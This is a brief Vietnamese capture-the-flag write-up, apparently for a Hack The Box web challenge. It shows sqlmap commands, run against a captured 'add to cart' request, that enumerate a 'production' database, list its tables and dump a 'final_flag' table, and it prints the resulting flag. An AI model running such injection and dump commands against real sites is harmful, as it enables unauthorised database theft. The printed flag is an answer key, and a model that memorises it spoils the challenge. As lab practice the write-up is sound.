<img width="464" height="472" alt="image" src="https://github.com/user-attachments/assets/3c9d5295-49c5-4917-bf7c-3b4e2886a9fe" />
Ấn add to cart trong shop, ta được:
<img width="604" height="561" alt="image" src="https://github.com/user-attachments/assets/bf5d4877-e6eb-4618-abfd-1e5b8b85af8d" />

sqlmap -r req.txt --batch --schema --random-agent --no-cast --tamper=between --level=5 --risk=3

=> nhận thấy có DB production

Dùng sqlmap -r req.txt --batch --random-agent --no-cast --tamper=between --level=5 --risk=3 -D production -tables, ta được:

<img width="145" height="172" alt="image" src="https://github.com/user-attachments/assets/f1e2d468-627b-47b3-ad89-e57870280521" />

=> final_flag

Dùng sqlmap -r req.txt --batch --random-agent --no-cast --tamper=between --level=5 --risk=3 -D production  -T final_flag --dump
, ta được:

HTB{n07_50_h4rd_r16h7?!}
